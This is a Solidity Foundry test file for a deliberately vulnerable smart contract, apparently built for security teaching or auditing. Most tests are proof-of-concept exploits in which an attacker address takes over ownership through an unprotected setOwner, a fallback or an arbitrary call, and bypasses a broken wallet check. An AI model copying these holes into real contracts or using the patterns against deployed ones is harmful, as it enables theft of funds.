// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../src/VulnerableContract.sol";

contract VulnerableContractTest is Test {
    VulnerableContract vuln;
    address owner = vm.addr(1);
    address wallet = address(0x2);
    address attacker = address(0x3);
    uint256 constant TEST_AMOUNT = 1 ether;

    function setUp() public {
        vm.prank(owner);
        vuln = new VulnerableContract(wallet);
    }

    function testConstructorCaseSensitivity() public {
        assertEq(vuln.walletAddress(), wallet);
    }

    function testIncorrectWalletModifier() public {
        vm.prank(wallet);
        vm.expectRevert();
        vuln.enableTokenTransfer();
        
        vm.prank(attacker);
        vuln.enableTokenTransfer();
        assertTrue(vuln.tokenTransfer());
    }

    function testWeakTransferProxyHash() public {
        bytes32 digest = keccak256(
            abi.encodePacked(
                bytes20(owner),
                bytes20(attacker),
                bytes32(TEST_AMOUNT)
            )
        );
        
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(1, digest);
        
        vm.prank(attacker);
        vuln.transferProxy(owner, attacker, TEST_AMOUNT, v, r, s);
    }

    function testOwnerChangeVulnerability() public {
        vm.prank(attacker);
        vuln.setOwner(attacker);
        assertEq(vuln.owner(), attacker);
    }

    function testDangerousFallback() public {
        bytes memory data = abi.encodeWithSignature("setOwner(address)", attacker);
        (bool success, ) = address(vuln).call(data);
        assertTrue(success);
    }

    function testArbitraryCall() public {
        bytes memory data = abi.encodeWithSignature("setOwner(address)", attacker);
        vm.prank(attacker);
        vuln.customCall(address(vuln), data);
        assertEq(vuln.owner(), attacker);
    }
}